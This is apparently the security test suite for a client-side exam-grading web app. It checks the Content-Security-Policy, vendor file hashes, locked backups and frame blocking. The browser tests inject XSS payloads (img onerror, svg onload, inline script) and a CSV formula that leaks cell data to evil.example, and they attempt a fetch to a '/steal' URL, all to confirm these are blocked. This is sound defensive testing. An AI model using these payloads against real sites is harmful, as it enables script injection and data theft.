"""Security tests. Each check matches a finding in the README's security review.

    python tests/security.py            # offline checks
    VERIFY_UPSTREAM=1 python tests/security.py   # also compare vendor files with npm (needs network)
"""
import hashlib, json, os, re, sys, urllib.request
from harness import OUT, SITE, app, wait_js

failures = []


def check(name, cond, detail=''):
    print(('ok    ' if cond else 'FAIL  ') + name + (f'  ({detail})' if detail and not cond else ''))
    if not cond:
        failures.append(name)


def static_checks():
    html = open(os.path.join(SITE, 'index.html')).read()
    csp = re.search(r'http-equiv="Content-Security-Policy"\s+content="([^"]+)"', html)
    check('index.html has a Content-Security-Policy', bool(csp))
    pol = dict((d.split()[0], d.split()[1:]) for d in csp.group(1).split(';') if d.strip()) if csp else {}
    check('CSP default-src is none', pol.get('default-src') == ["'none'"])
    # 'wasm-unsafe-eval' lets the page compile WebAssembly (the handwriting model); it does not allow eval.
    check('CSP scripts only from the site itself', pol.get('script-src') == ["'self'", "'wasm-unsafe-eval'"])
    check('CSP has no unsafe-inline or unsafe-eval', 'unsafe' not in csp.group(1).replace("'wasm-unsafe-eval'", ''))
    check('CSP connections stay on the site', set(pol.get('connect-src', [])) <= {"'self'", 'blob:'})
    check('CSP blocks form posts and base tag tricks', pol.get('form-action') == ["'none'"] and pol.get('base-uri') == ["'none'"])
    check('no referrer is sent', 'name="referrer" content="no-referrer"' in html)
    srcs = re.findall(r'<(?:script|link)[^>]+(?:src|href)="([^"]+)"', html)
    check('every script and stylesheet is local', all(not re.match(r'(https?:)?//', s) for s in srcs), str(srcs))
    for f in sorted(os.listdir(os.path.join(SITE, 'js'))):
        code = open(os.path.join(SITE, 'js', f)).read()
        check(f'js/{f} has no eval, new Function or string timers',
              not re.search(r'\beval\s*\(|new\s+Function\s*\(|setTimeout\s*\(\s*[\'"`]|document\.write', code))
        check(f'js/{f} makes no network calls', not re.search(r'\bfetch\s*\(|XMLHttpRequest|WebSocket|sendBeacon|EventSource', code))
    hw_js = open(os.path.join(SITE, 'js', 'handwriting.js')).read()
    check('handwriting model loads only from this site', 'env.allowRemoteModels = false' in hw_js and "new URL('vendor/', document.baseURI)" in hw_js)
    app_js = open(os.path.join(SITE, 'js', 'app.js')).read()
    check('pdf.js runs with font eval and XFA off', 'isEvalSupported: false' in app_js and 'enableXfa: false' in app_js)
    links = re.findall(r'<a [^>]*href="https?://[^"]+"[^>]*>', html)
    check('outside links send no referrer and no opener', all('noopener' in a and 'noreferrer' in a for a in links), str(links))
    check('the GitHub link made in code sends no referrer', "a.rel = 'noopener noreferrer'" in app_js)

    sums = dict(reversed(l.split()) for l in open(os.path.join(SITE, 'vendor', 'SHA256SUMS')) if l.strip())
    for name, want in sums.items():
        got = hashlib.sha256(open(os.path.join(SITE, 'vendor', name), 'rb').read()).hexdigest()
        check(f'vendor/{name} matches SHA256SUMS', got == want)
    if os.environ.get('VERIFY_UPSTREAM'):
        for line in open(os.path.join(SITE, 'vendor', 'SOURCES')):
            name, url = line.split()
            got = hashlib.sha256(urllib.request.urlopen(url, timeout=60).read()).hexdigest()
            check(f'vendor/{name} is byte-identical to {url}', got == sums[name])


XSS = ['<img src=x onerror="window.__xss=1">', '"><svg onload="window.__xss=1">', "'><script>window.__xss=1</script>",
       '{red|<img src=x onerror=window.__xss=1>}', '=HYPERLINK("http://evil.example/?"&A1)']


def browser_checks():
    with app() as s:
        pg = s.page
        # Hostile text in every field that is shown back on screen.
        pg.fill('#exName', XSS[0]); pg.press('#exName', 'Tab')
        pg.fill('#exTitle', XSS[3]); pg.press('#exTitle', 'Tab')
        pg.click('[data-tab=roster]')
        pg.fill('#rosterPaste', 'name.#,name,section\n' + '\n'.join(f'evil.{i},{json.dumps(x)},{json.dumps(x)}' for i, x in enumerate(XSS)))
        pg.click('#rosterImportPaste')
        pg.click('[data-tab=key]')
        pg.fill('#keyText', '1. A\n' + XSS[1])
        for tab in ['exam', 'roster', 'key', 'sheets', 'scan', 'results']:
            pg.click(f'[data-tab={tab}]')
        pg.click('[data-tab=sheets]')
        pg.check('input[name=sheetMode][value=roster]')
        pg.click('#sheetGenerate')
        pg.wait_for_selector('#sheetDownload:not([hidden])')
        check('hostile names never run as code', pg.evaluate('window.__xss') is None)
        check('hostile names never become elements', pg.evaluate("document.querySelectorAll('img[src=x], svg[onload]').length") == 0)

        # A hand-made backup with markup in ids and fields.
        evil = {'version': 2, 'roster': [{'id': 'a.1', 'name': XSS[1], 'section': XSS[2], 'key': 1}],
                'exams': [{'id': XSS[0], 'name': XSS[1], 'numQuestions': 3, 'keyText': '1. A',
                           'results': [{'id': XSS[1], 'source': XSS[0], 'num': '1', 'answers': ['A', '<b>', 'C'],
                                        'hold': {'note': XSS[2]}, 'flags': [{'q': 1, 'type': XSS[0]}], 'warnings': [XSS[1]]}]}],
                'activeExamId': XSS[0]}
        path = os.path.join(OUT, 'evil-backup.json')
        json.dump(evil, open(path, 'w'))
        pg.click('[data-tab=exam]')
        pg.set_input_files('#dataImport', path)
        wait_js(pg, "window.__omrApp.data.roster.length === 1")
        pg.click('[data-tab=results]')
        pg.click('#resultsTable button[data-review]')
        pg.wait_for_timeout(300)
        pg.keyboard.press('Escape')
        ids = pg.evaluate('window.__omrApp.data.exams.flatMap(e => [e.id, ...e.results.map(r => r.id)])')
        check('restored ids are plain', all(re.fullmatch(r'[a-z0-9]+', i, re.I) for i in ids), str(ids))
        check('hostile backup never runs as code', pg.evaluate('window.__xss') is None)
        check('hostile backup never becomes elements', pg.evaluate("document.querySelectorAll('img[src=x], svg[onload], script:not([src])').length") == 0)

        # CSV exports defuse formulas.
        with pg.expect_download() as dl:
            pg.click('#csvResults')
        csv = open(dl.value.path()).read()
        check('CSV cells cannot start a formula', not re.search(r'(^|,)"?[=+@]', csv, re.M), csv[:200])

        # Locked backup round trip through the UI.
        pg.click('[data-tab=exam]')
        with pg.expect_download() as dl:
            pg.click('#dataExport')
            pg.fill('#passOne', 'correct horse battery')
            pg.fill('#passTwo', 'correct horse battery')
            pg.click('#passOk')
        locked = open(dl.value.path()).read()
        check('locked backup holds no plain names', 'onerror' not in locked and '"roster"' not in locked)
        pg.click('#dataWipe')
        pg.set_input_files('#dataImport', dl.value.path())
        pg.fill('#passOne', 'wrong passphrase')
        pg.click('#passOk')
        pg.wait_for_timeout(1500)
        check('wrong passphrase restores nothing', pg.evaluate('window.__omrApp.data.roster.length') == 0)
        pg.set_input_files('#dataImport', dl.value.path())
        pg.fill('#passOne', 'correct horse battery')
        pg.click('#passOk')
        wait_js(pg, "window.__omrApp.data.roster.length === 1")
        check('right passphrase restores the data', True)

        # The page cannot reach other sites, even if code tried.
        blocked = pg.evaluate("""async () => {
            try { await fetch('https://example.com/steal?x=1'); return 'sent'; } catch (e) { return 'blocked'; } }""")
        check('fetch to another site is blocked', blocked == 'blocked')
        pg.evaluate("() => { const i = new Image(); i.src = 'https://example.com/pixel.gif'; document.body.append(i); }")
        pg.wait_for_timeout(300)
        # page.evaluate itself may eval (DevTools allows it), so ask the page's own context to eval.
        try:
            pg.wait_for_function('window.__never', timeout=2000)
            evaluated = 'ran'
        except Exception as e:
            evaluated = 'blocked' if 'unsafe-eval' in str(e) else str(e)
        check('eval is blocked', evaluated == 'blocked', evaluated)
        check('the pixel request was stopped by the CSP', 'https://example.com/pixel.gif' in s.csp_blocked)
        inline = pg.evaluate("""() => { const s = document.createElement('script'); s.textContent = 'window.__inline = 1';
            document.body.append(s); return window.__inline === undefined ? 'blocked' : 'ran'; }""")
        check('injected inline script is blocked', inline == 'blocked')
        v = s.csp_violations()
        check('the CSP reported the blocked attempts', any('connect-src' in x for x in v) and any('img-src' in x for x in v), str(v))
        check('no request ever left localhost', not s.foreign_requests(), str(s.foreign_requests()))

        # Wiping removes everything, including stored scan images.
        pg.click('[data-tab=exam]')
        pg.click('#dataWipe')
        pg.wait_for_timeout(300)
        left = pg.evaluate("""async () => ({ ls: Object.keys(localStorage).filter(k => k.startsWith('lambdagrader')).length,
            ls2: JSON.parse(localStorage.getItem('lambdagrader:v1')).roster.length, scans: (await ScanStore.keys()).length })""")
        check('erase everything leaves no roster or scans', left['ls2'] == 0 and left['scans'] == 0, str(left))

        # Another site cannot frame the app.
        framer = s.context.new_page()
        framer.set_content(f'<iframe id=f src="{s.base}" width=800 height=600></iframe>')
        framer.wait_for_timeout(1500)
        text = framer.frame_locator('#f').locator('body').inner_text()
        check('app refuses to run inside a frame', 'does not run inside another page' in text, text[:80])
        check('no unexpected console errors', not [e for e in s.errors if 'Content Security Policy' not in e and 'Failed to fetch' not in e and 'ERR_' not in e], str(s.errors))


def main():
    static_checks()
    browser_checks()
    if failures:
        print('FAILED:', failures)
        sys.exit(1)
    print('ALL PASSED')


if __name__ == '__main__':
    main()
